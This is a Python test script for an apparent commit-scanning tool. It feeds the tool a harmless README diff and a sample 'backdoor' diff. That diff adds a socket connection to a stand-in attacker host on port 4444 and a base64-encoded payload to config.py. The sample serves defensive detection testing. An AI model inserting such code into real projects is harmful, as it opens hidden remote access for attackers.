import subprocess
import os

def test_analysis(message, diff):
    print(f"Testing with message: {message}")
    # Simulate calling analyze.py via shell (similar to how GitHub Action will do it)
    env = os.environ.copy()
    env["SENTINEL_NO_NLP"] = "1"
    try:
        result = subprocess.run(
            ["python", "analyze.py", "--message", message, "--diff", diff],
            capture_output=True,
            text=True,
            check=True,
            env=env
        )
        print(result.stdout)
    except subprocess.CalledProcessError as e:
        print(f"Analysis flagged as suspicious (Return code {e.returncode}):")
        print(e.stdout)

if __name__ == "__main__":
    # Test 1: Safe looking commit
    test_analysis("Fix typo in README", "--- a/README.md\n+++ b/README.md\n-Hello WRold\n+Hello World")
    
    print("\n" + "="*50 + "\n")
    
    # Test 2: Suspicious looking commit (triggers heuristic alert)
    test_analysis("Critical fix with backdoor", "--- a/config.py\n+++ b/config.py\n+import socket\n+import base64\n+s = socket.socket()\n+s.connect(('malicious.com', 4444))\n+payload = base64.b64decode('ZXZhbCgic2VsZi1kZXN0cnVjdCIp')")
